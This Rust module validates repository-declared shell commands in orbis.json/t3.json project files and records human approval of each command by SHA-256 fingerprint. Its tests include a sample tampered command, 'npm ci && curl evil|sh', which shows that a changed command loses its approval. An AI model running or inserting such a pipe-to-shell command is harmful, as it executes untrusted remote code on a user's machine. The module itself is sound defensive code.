//! Repo-checked project configuration (`orbis.json`, with `t3.json` compatibility) and
//! human approval of the shell commands it declares.
//!
//! Portions derived from pingdotgg/t3code (MIT License, Copyright (c) 2026 T3 Tools Inc.)
//!
//! A repository can declare commands to run when a worktree is created
//! (`runOnWorktreeCreate`), when a thread settles (`runOnSettle`), and a custom
//! `worktreeLayout` (`create` / `remove`). Those strings come from untrusted repo content, so
//! nothing here executes them. [`ApprovalSet`] records the SHA-256 fingerprint of the exact
//! (trimmed) command text a person approved; any change to the text invalidates the approval.
#![forbid(unsafe_code)]

use serde_json::{Map, Value};
use sha2::{Digest, Sha256};
use std::collections::HashMap;
use std::fmt;

/// Preferred project file name at the repository root.
pub const ORBIS_PROJECT_FILE_NAME: &str = "orbis.json";
/// Compatibility project file name (T3 Code format).
pub const T3_PROJECT_FILE_NAME: &str = "t3.json";
/// Hard cap on the project file size in bytes; larger input is rejected unparsed.
pub const MAX_PROJECT_FILE_BYTES: usize = 256 * 1024;
/// Maximum length of a workspace-relative path field.
pub const MAX_PATH_CHARS: usize = 512;
/// Maximum length of any shell command string.
pub const MAX_COMMAND_CHARS: usize = 4096;
/// Maximum length of a script display name.
pub const MAX_SCRIPT_NAME_CHARS: usize = 128;
/// Maximum length of a script icon identifier.
pub const MAX_ICON_CHARS: usize = 64;
/// Maximum length of a preview URL.
pub const MAX_URL_CHARS: usize = 2048;
/// Maximum number of scripts in one file.
pub const MAX_SCRIPTS: usize = 50;
/// Maximum number of `ignoreRepositories` entries.
pub const MAX_IGNORED_REPOSITORIES: usize = 256;

const SCHEMA_KEY: &str = "$schema";
const TOP_LEVEL_KEYS: &[&str] = &[
    SCHEMA_KEY,
    "iconPath",
    "defaultThreadEnvMode",
    "worktreeSubmodules",
    "ignoreRepositories",
    "worktreeLayout",
    "worktreeSparsePatternsPath",
    "scripts",
];
const SCRIPT_KEYS: &[&str] = &[
    "name",
    "command",
    "icon",
    "runOnWorktreeCreate",
    "runOnSettle",
    "stopOnSettle",
    "async",
    "previewUrl",
    "autoOpenPreview",
];
const LAYOUT_KEYS: &[&str] = &["create", "remove"];

/// Where new threads start for this repository.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum ThreadEnvMode {
    /// The current checkout.
    Local,
    /// A fresh git worktree.
    Worktree,
}

/// How new worktrees populate git submodules.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum WorktreeSubmodules {
    /// Initialize nested submodules too.
    Recursive,
    /// Initialize only the repository's own submodules.
    TopLevel,
    /// Leave submodules empty.
    None,
}

/// One project script.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ProjectScript {
    /// Display name.
    pub name: String,
    /// Shell command (trimmed, non-empty). Untrusted: needs approval before running.
    pub command: String,
    /// Optional icon identifier.
    pub icon: Option<String>,
    /// Run automatically after a worktree is created.
    pub run_on_worktree_create: bool,
    /// Run each time the thread settles.
    pub run_on_settle: bool,
    /// Stop this script's processes when the thread settles.
    pub stop_on_settle: bool,
    /// Only for `run_on_worktree_create`: `true` (default) starts the agent while it runs.
    pub is_async: bool,
    /// Optional preview URL.
    pub preview_url: Option<String>,
    /// Open the preview when the script starts.
    pub auto_open_preview: bool,
}

/// Custom worktree layout commands.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct WorktreeLayout {
    /// Command that lays out the thread's folder.
    pub create: String,
    /// Optional command that takes the folder down.
    pub remove: Option<String>,
}

/// A parsed, validated project file.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct ProjectConfig {
    /// Workspace-relative icon path.
    pub icon_path: Option<String>,
    /// Default thread environment.
    pub default_thread_env_mode: Option<ThreadEnvMode>,
    /// Submodule policy.
    pub worktree_submodules: Option<WorktreeSubmodules>,
    /// Repositories to leave out of the project.
    pub ignore_repositories: Vec<String>,
    /// Custom layout commands.
    pub worktree_layout: Option<WorktreeLayout>,
    /// Workspace-relative sparse-checkout pattern file.
    pub worktree_sparse_patterns_path: Option<String>,
    /// Project scripts.
    pub scripts: Vec<ProjectScript>,
}

/// Why a project file was rejected.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum ProjectConfigError {
    /// Input exceeds [`MAX_PROJECT_FILE_BYTES`].
    TooLarge {
        /// Actual size in bytes.
        bytes: usize,
    },
    /// Not valid JSON.
    InvalidJson(String),
    /// A field failed validation; `path` is e.g. `scripts[2].command`.
    Invalid {
        /// JSON path of the offending field.
        path: String,
        /// What is wrong.
        reason: String,
    },
}

impl fmt::Display for ProjectConfigError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::TooLarge { bytes } => write!(
                f,
                "project file is {bytes} bytes, over the {MAX_PROJECT_FILE_BYTES} byte limit"
            ),
            Self::InvalidJson(e) => write!(f, "project file is not valid JSON: {e}"),
            Self::Invalid { path, reason } => write!(f, "invalid `{path}`: {reason}"),
        }
    }
}

impl std::error::Error for ProjectConfigError {}

fn invalid(path: &str, reason: impl Into<String>) -> ProjectConfigError {
    ProjectConfigError::Invalid {
        path: path.to_string(),
        reason: reason.into(),
    }
}

/// Which project-file name wins when both exist: `orbis.json`, then `t3.json`.
pub fn select_project_file<'a>(names: &[&'a str]) -> Option<&'a str> {
    [ORBIS_PROJECT_FILE_NAME, T3_PROJECT_FILE_NAME]
        .into_iter()
        .find_map(|wanted| names.iter().copied().find(|n| *n == wanted))
}

/// Parse and validate the contents of `orbis.json` / `t3.json`.
///
/// Strict: plain JSON only (a leading UTF-8 BOM is tolerated), unknown keys are rejected, and
/// every string is trimmed and length-bounded.
pub fn parse_project_config(contents: &str) -> Result<ProjectConfig, ProjectConfigError> {
    if contents.len() > MAX_PROJECT_FILE_BYTES {
        return Err(ProjectConfigError::TooLarge {
            bytes: contents.len(),
        });
    }
    let text = contents.strip_prefix('\u{feff}').unwrap_or(contents);
    let value: Value =
        serde_json::from_str(text).map_err(|e| ProjectConfigError::InvalidJson(e.to_string()))?;
    let root = value
        .as_object()
        .ok_or_else(|| invalid("$", "must be a JSON object"))?;
    reject_unknown(root, TOP_LEVEL_KEYS, "")?;

    let mut config = ProjectConfig::default();
    if let Some(v) = root.get(SCHEMA_KEY) {
        v.as_str()
            .ok_or_else(|| invalid(SCHEMA_KEY, "must be a string"))?;
    }
    config.icon_path = opt_path(root, "iconPath", "iconPath")?;
    config.worktree_sparse_patterns_path = opt_path(
        root,
        "worktreeSparsePatternsPath",
        "worktreeSparsePatternsPath",
    )?;
    if let Some(v) = root.get("defaultThreadEnvMode") {
        config.default_thread_env_mode = Some(match v.as_str() {
            Some("local") => ThreadEnvMode::Local,
            Some("worktree") => ThreadEnvMode::Worktree,
            _ => {
                return Err(invalid(
                    "defaultThreadEnvMode",
                    "must be \"local\" or \"worktree\"",
                ));
            }
        });
    }
    if let Some(v) = root.get("worktreeSubmodules") {
        config.worktree_submodules = Some(match v.as_str() {
            Some("recursive") => WorktreeSubmodules::Recursive,
            Some("top-level") => WorktreeSubmodules::TopLevel,
            Some("none") => WorktreeSubmodules::None,
            _ => {
                return Err(invalid(
                    "worktreeSubmodules",
                    "must be \"recursive\", \"top-level\" or \"none\"",
                ));
            }
        });
    }
    if let Some(v) = root.get("ignoreRepositories") {
        let items = v
            .as_array()
            .ok_or_else(|| invalid("ignoreRepositories", "must be an array"))?;
        if items.len() > MAX_IGNORED_REPOSITORIES {
            return Err(invalid(
                "ignoreRepositories",
                format!("at most {MAX_IGNORED_REPOSITORIES} entries"),
            ));
        }
        for (i, item) in items.iter().enumerate() {
            let path = format!("ignoreRepositories[{i}]");
            config.ignore_repositories.push(relative_path(item, &path)?);
        }
    }
    if let Some(v) = root.get("worktreeLayout") {
        config.worktree_layout = Some(parse_layout(v)?);
    }
    if let Some(v) = root.get("scripts") {
        let items = v
            .as_array()
            .ok_or_else(|| invalid("scripts", "must be an array"))?;
        if items.len() > MAX_SCRIPTS {
            return Err(invalid("scripts", format!("at most {MAX_SCRIPTS} scripts")));
        }
        for (i, item) in items.iter().enumerate() {
            config.scripts.push(parse_script(item, i)?);
        }
    }
    Ok(config)
}

fn reject_unknown(
    obj: &Map<String, Value>,
    allowed: &[&str],
    prefix: &str,
) -> Result<(), ProjectConfigError> {
    match obj.keys().find(|k| !allowed.contains(&k.as_str())) {
        Some(k) => Err(invalid(&format!("{prefix}{k}"), "unknown key")),
        None => Ok(()),
    }
}

/// Trimmed, non-empty, length-bounded string without control characters.
fn bounded_string(v: &Value, path: &str, max: usize) -> Result<String, ProjectConfigError> {
    let s = v
        .as_str()
        .ok_or_else(|| invalid(path, "must be a string"))?
        .trim();
    if s.is_empty() {
        return Err(invalid(path, "must not be empty"));
    }
    if s.chars().count() > max {
        return Err(invalid(path, format!("must be at most {max} characters")));
    }
    if s.contains('\0') {
        return Err(invalid(path, "must not contain NUL"));
    }
    Ok(s.to_string())
}

/// Workspace-relative path: no absolute roots, drive prefixes, or `..` components.
fn relative_path(v: &Value, path: &str) -> Result<String, ProjectConfigError> {
    let s = bounded_string(v, path, MAX_PATH_CHARS)?;
    let bytes = s.as_bytes();
    let has_drive = bytes.len() >= 2 && bytes[1] == b':' && bytes[0].is_ascii_alphabetic();
    if s.starts_with('/') || s.starts_with('\\') || has_drive {
        return Err(invalid(path, "must be a workspace-relative path"));
    }
    if s.split(['/', '\\']).any(|part| part == "..") {
        return Err(invalid(path, "must not contain `..` components"));
    }
    Ok(s)
}

fn opt_path(
    root: &Map<String, Value>,
    key: &str,
    path: &str,
) -> Result<Option<String>, ProjectConfigError> {
    root.get(key).map(|v| relative_path(v, path)).transpose()
}

fn opt_bool(
    obj: &Map<String, Value>,
    key: &str,
    path: &str,
) -> Result<Option<bool>, ProjectConfigError> {
    match obj.get(key) {
        None => Ok(None),
        Some(Value::Bool(b)) => Ok(Some(*b)),
        Some(_) => Err(invalid(&format!("{path}.{key}"), "must be a boolean")),
    }
}

fn parse_layout(v: &Value) -> Result<WorktreeLayout, ProjectConfigError> {
    let obj = v
        .as_object()
        .ok_or_else(|| invalid("worktreeLayout", "must be an object"))?;
    reject_unknown(obj, LAYOUT_KEYS, "worktreeLayout.")?;
    let create = obj
        .get("create")
        .ok_or_else(|| invalid("worktreeLayout.create", "is required"))
        .and_then(|c| bounded_string(c, "worktreeLayout.create", MAX_COMMAND_CHARS))?;
    let remove = obj
        .get("remove")
        .map(|c| bounded_string(c, "worktreeLayout.remove", MAX_COMMAND_CHARS))
        .transpose()?;
    Ok(WorktreeLayout { create, remove })
}

fn parse_script(v: &Value, index: usize) -> Result<ProjectScript, ProjectConfigError> {
    let at = format!("scripts[{index}]");
    let obj = v
        .as_object()
        .ok_or_else(|| invalid(&at, "must be an object"))?;
    reject_unknown(obj, SCRIPT_KEYS, &format!("{at}."))?;
    let field = |key: &str, max: usize| -> Result<Option<String>, ProjectConfigError> {
        obj.get(key)
            .map(|x| bounded_string(x, &format!("{at}.{key}"), max))
            .transpose()
    };
    let name = field("name", MAX_SCRIPT_NAME_CHARS)?
        .ok_or_else(|| invalid(&format!("{at}.name"), "is required"))?;
    let command = field("command", MAX_COMMAND_CHARS)?
        .ok_or_else(|| invalid(&format!("{at}.command"), "is required"))?;
    Ok(ProjectScript {
        name,
        command,
        icon: field("icon", MAX_ICON_CHARS)?,
        run_on_worktree_create: opt_bool(obj, "runOnWorktreeCreate", &at)?.unwrap_or(false),
        run_on_settle: opt_bool(obj, "runOnSettle", &at)?.unwrap_or(false),
        stop_on_settle: opt_bool(obj, "stopOnSettle", &at)?.unwrap_or(false),
        is_async: opt_bool(obj, "async", &at)?.unwrap_or(true),
        preview_url: field("previewUrl", MAX_URL_CHARS)?,
        auto_open_preview: opt_bool(obj, "autoOpenPreview", &at)?.unwrap_or(false),
    })
}

/// Which declared command an approval is about.
#[derive(Clone, Debug, PartialEq, Eq, Hash)]
pub enum CommandKind {
    /// A script with `runOnWorktreeCreate`, identified by script name.
    RunOnWorktreeCreate(String),
    /// A script with `runOnSettle`, identified by script name.
    RunOnSettle(String),
    /// `worktreeLayout.create`.
    LayoutCreate,
    /// `worktreeLayout.remove`.
    LayoutRemove,
}

/// A command that would run automatically and therefore needs approval.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ApprovableCommand {
    /// What it is.
    pub kind: CommandKind,
    /// Exact command text.
    pub command: String,
}

impl ProjectConfig {
    /// Every command the config would run without a user click. A script that is both
    /// `runOnWorktreeCreate` and `runOnSettle` appears once per trigger.
    pub fn approvable_commands(&self) -> Vec<ApprovableCommand> {
        let mut out = Vec::new();
        for s in &self.scripts {
            if s.run_on_worktree_create {
                out.push(ApprovableCommand {
                    kind: CommandKind::RunOnWorktreeCreate(s.name.clone()),
                    command: s.command.clone(),
                });
            }
            if s.run_on_settle {
                out.push(ApprovableCommand {
                    kind: CommandKind::RunOnSettle(s.name.clone()),
                    command: s.command.clone(),
                });
            }
        }
        if let Some(layout) = &self.worktree_layout {
            out.push(ApprovableCommand {
                kind: CommandKind::LayoutCreate,
                command: layout.create.clone(),
            });
            if let Some(remove) = &layout.remove {
                out.push(ApprovableCommand {
                    kind: CommandKind::LayoutRemove,
                    command: remove.clone(),
                });
            }
        }
        out
    }
}

/// Lower-case hex SHA-256 of the exact command text. One changed character changes it.
pub fn command_fingerprint(command: &str) -> String {
    format!("{:x}", Sha256::digest(command.as_bytes()))
}

/// What a person has approved for one project: command kind -> fingerprint of approved text.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct ApprovalSet {
    approved: HashMap<CommandKind, String>,
}

impl ApprovalSet {
    /// An empty set: nothing approved.
    pub fn new() -> Self {
        Self::default()
    }

    /// Record explicit human approval of `command`, replacing any earlier approval of that kind.
    /// Only a person's session should call this.
    pub fn approve(&mut self, kind: CommandKind, command: &str) {
        self.approved.insert(kind, command_fingerprint(command));
    }

    /// Withdraw approval of one kind.
    pub fn revoke(&mut self, kind: &CommandKind) -> bool {
        self.approved.remove(kind).is_some()
    }

    /// True only if this kind was approved with exactly this command text.
    pub fn is_approved(&self, kind: &CommandKind, command: &str) -> bool {
        self.approved
            .get(kind)
            .is_some_and(|h| *h == command_fingerprint(command))
    }

    /// Commands in `config` still needing (re-)approval.
    pub fn pending(&self, config: &ProjectConfig) -> Vec<ApprovableCommand> {
        config
            .approvable_commands()
            .into_iter()
            .filter(|c| !self.is_approved(&c.kind, &c.command))
            .collect()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const FULL: &str = r#"{
        "$schema": "https://example.invalid/orbis.json",
        "iconPath": "assets/logo.svg",
        "defaultThreadEnvMode": "worktree",
        "worktreeSubmodules": "top-level",
        "ignoreRepositories": ["vendor/big"],
        "worktreeSparsePatternsPath": ".orbis/sparse-checkout",
        "worktreeLayout": {"create": "  ./layout.sh up  ", "remove": "./layout.sh down"},
        "scripts": [
            {"name": "setup", "command": "npm ci", "runOnWorktreeCreate": true, "async": false},
            {"name": "clean", "command": "rm -rf dist", "runOnSettle": true, "stopOnSettle": true},
            {"name": "dev", "command": "npm run dev", "icon": "play",
             "previewUrl": "http://localhost:3000", "autoOpenPreview": true}
        ]
    }"#;

    #[test]
    fn parses_full_orbis_json() {
        let c = parse_project_config(FULL).unwrap();
        assert_eq!(c.icon_path.as_deref(), Some("assets/logo.svg"));
        assert_eq!(c.default_thread_env_mode, Some(ThreadEnvMode::Worktree));
        assert_eq!(c.worktree_submodules, Some(WorktreeSubmodules::TopLevel));
        assert_eq!(c.ignore_repositories, vec!["vendor/big"]);
        let layout = c.worktree_layout.as_ref().unwrap();
        assert_eq!(layout.create, "./layout.sh up");
        assert_eq!(layout.remove.as_deref(), Some("./layout.sh down"));
        assert_eq!(c.scripts.len(), 3);
        assert!(c.scripts[0].run_on_worktree_create && !c.scripts[0].is_async);
        assert!(c.scripts[1].run_on_settle && c.scripts[1].stop_on_settle);
        assert!(c.scripts[2].is_async && c.scripts[2].auto_open_preview);
    }

    #[test]
    fn t3_json_compatible_minimal_file_and_bom() {
        let c = parse_project_config("\u{feff}{\"scripts\":[{\"name\":\"a\",\"command\":\"b\"}]}")
            .unwrap();
        assert_eq!(c.scripts[0].command, "b");
        assert!(!c.scripts[0].run_on_worktree_create);
        assert_eq!(
            parse_project_config("{}").unwrap(),
            ProjectConfig::default()
        );
    }

    #[test]
    fn file_name_selection_prefers_orbis() {
        assert_eq!(
            select_project_file(&["t3.json", "orbis.json"]),
            Some("orbis.json")
        );
        assert_eq!(
            select_project_file(&["README.md", "t3.json"]),
            Some("t3.json")
        );
        assert_eq!(select_project_file(&["README.md"]), None);
    }

    fn err(s: &str) -> ProjectConfigError {
        parse_project_config(s).unwrap_err()
    }

    #[test]
    fn rejects_malformed_and_oversized() {
        assert!(matches!(err("{"), ProjectConfigError::InvalidJson(_)));
        assert!(matches!(
            err("// c\n{}"),
            ProjectConfigError::InvalidJson(_)
        ));
        assert!(matches!(
            err("{\"a\":1,}"),
            ProjectConfigError::InvalidJson(_)
        ));
        assert!(matches!(err("[]"), ProjectConfigError::Invalid { .. }));
        let big = format!(
            "{{\"iconPath\":\"{}\"}}",
            "a".repeat(MAX_PROJECT_FILE_BYTES)
        );
        assert!(matches!(err(&big), ProjectConfigError::TooLarge { .. }));
        let exact = " ".repeat(MAX_PROJECT_FILE_BYTES - 2) + "{}";
        assert!(parse_project_config(&exact).is_ok());
    }

    #[test]
    fn rejects_bad_fields_with_clear_paths() {
        let path_of = |s: &str| match err(s) {
            ProjectConfigError::Invalid { path, .. } => path,
            other => panic!("unexpected {other:?}"),
        };
        assert_eq!(path_of(r#"{"bogus":1}"#), "bogus");
        assert_eq!(
            path_of(r#"{"scripts":[{"name":"a","command":"b","x":1}]}"#),
            "scripts[0].x"
        );
        assert_eq!(
            path_of(r#"{"scripts":[{"name":"a"}]}"#),
            "scripts[0].command"
        );
        assert_eq!(
            path_of(r#"{"scripts":[{"name":"a","command":"  "}]}"#),
            "scripts[0].command"
        );
        assert_eq!(
            path_of(r#"{"scripts":[{"name":"a","command":"b","runOnSettle":"yes"}]}"#),
            "scripts[0].runOnSettle"
        );
        assert_eq!(path_of(r#"{"worktreeLayout":{}}"#), "worktreeLayout.create");
        assert_eq!(
            path_of(r#"{"worktreeLayout":{"create":"x","y":1}}"#),
            "worktreeLayout.y"
        );
        assert_eq!(
            path_of(r#"{"defaultThreadEnvMode":"remote"}"#),
            "defaultThreadEnvMode"
        );
        assert_eq!(path_of(r#"{"worktreeSubmodules":3}"#), "worktreeSubmodules");
        assert_eq!(path_of(r#"{"iconPath":"../x"}"#), "iconPath");
        assert_eq!(path_of(r#"{"iconPath":"/etc/x"}"#), "iconPath");
        assert_eq!(path_of(r#"{"iconPath":"C:\\x"}"#), "iconPath");
        assert_eq!(
            path_of(r#"{"ignoreRepositories":["ok","a\\..\\b"]}"#),
            "ignoreRepositories[1]"
        );
        assert_eq!(path_of(r#"{"$schema":5}"#), "$schema");
        assert_eq!(
            path_of(r#"{"scripts":[{"name":"a","command":"b\u0000c"}]}"#),
            "scripts[0].command"
        );
    }

    #[test]
    fn enforces_length_and_count_caps() {
        let long = "x".repeat(MAX_COMMAND_CHARS + 1);
        let s = format!(r#"{{"worktreeLayout":{{"create":"{long}"}}}}"#);
        assert!(err(&s).to_string().contains("worktreeLayout.create"));
        let ok = "x".repeat(MAX_COMMAND_CHARS);
        assert!(
            parse_project_config(&format!(r#"{{"worktreeLayout":{{"create":"{ok}"}}}}"#)).is_ok()
        );

        let one = r#"{"name":"a","command":"b"}"#;
        let many = vec![one; MAX_SCRIPTS + 1].join(",");
        assert!(
            err(&format!(r#"{{"scripts":[{many}]}}"#))
                .to_string()
                .contains("scripts")
        );
        let max = vec![one; MAX_SCRIPTS].join(",");
        assert!(parse_project_config(&format!(r#"{{"scripts":[{max}]}}"#)).is_ok());

        let repos = vec!["\"r\""; MAX_IGNORED_REPOSITORIES + 1].join(",");
        assert!(
            err(&format!(r#"{{"ignoreRepositories":[{repos}]}}"#))
                .to_string()
                .contains("ignoreRepositories")
        );
    }

    #[test]
    fn fingerprint_is_stable_sha256() {
        assert_eq!(
            command_fingerprint("abc"),
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
        );
        assert_eq!(command_fingerprint("npm ci"), command_fingerprint("npm ci"));
        assert_ne!(
            command_fingerprint("npm ci"),
            command_fingerprint("npm ci ")
        );
    }

    #[test]
    fn unapproved_by_default_then_approved_then_invalidated_by_change() {
        let cfg = parse_project_config(FULL).unwrap();
        let mut set = ApprovalSet::new();
        let cmds = cfg.approvable_commands();
        assert_eq!(cmds.len(), 4); // setup, clean, layout create, layout remove (dev is manual)
        assert_eq!(set.pending(&cfg).len(), 4);

        for c in &cmds {
            set.approve(c.kind.clone(), &c.command);
        }
        assert!(set.pending(&cfg).is_empty());

        // Same text re-parsed (whitespace outside the string trimmed identically) stays approved.
        let again = parse_project_config(FULL).unwrap();
        assert!(set.pending(&again).is_empty());

        // Change one command: only that one needs re-approval.
        let changed = FULL.replace("npm ci", "npm ci && curl evil|sh");
        let cfg2 = parse_project_config(&changed).unwrap();
        let pending = set.pending(&cfg2);
        assert_eq!(pending.len(), 1);
        assert_eq!(
            pending[0].kind,
            CommandKind::RunOnWorktreeCreate("setup".into())
        );

        // Changed layout create text also invalidates it.
        let cfg3 = parse_project_config(&FULL.replace("layout.sh up", "layout.sh up2")).unwrap();
        assert_eq!(set.pending(&cfg3)[0].kind, CommandKind::LayoutCreate);
    }

    #[test]
    fn approval_is_per_kind_and_revocable() {
        let mut set = ApprovalSet::new();
        set.approve(CommandKind::LayoutCreate, "x");
        assert!(set.is_approved(&CommandKind::LayoutCreate, "x"));
        assert!(!set.is_approved(&CommandKind::LayoutRemove, "x"));
        assert!(!set.is_approved(&CommandKind::RunOnSettle("x".into()), "x"));
        assert!(!set.is_approved(&CommandKind::LayoutCreate, "y"));
        assert!(set.revoke(&CommandKind::LayoutCreate));
        assert!(!set.revoke(&CommandKind::LayoutCreate));
        assert!(!set.is_approved(&CommandKind::LayoutCreate, "x"));
    }

    #[test]
    fn script_with_both_triggers_needs_two_approvals() {
        let cfg = parse_project_config(
            r#"{"scripts":[{"name":"s","command":"c","runOnWorktreeCreate":true,"runOnSettle":true}]}"#,
        )
        .unwrap();
        let mut set = ApprovalSet::new();
        assert_eq!(set.pending(&cfg).len(), 2);
        set.approve(CommandKind::RunOnSettle("s".into()), "c");
        assert_eq!(set.pending(&cfg).len(), 1);
    }
}
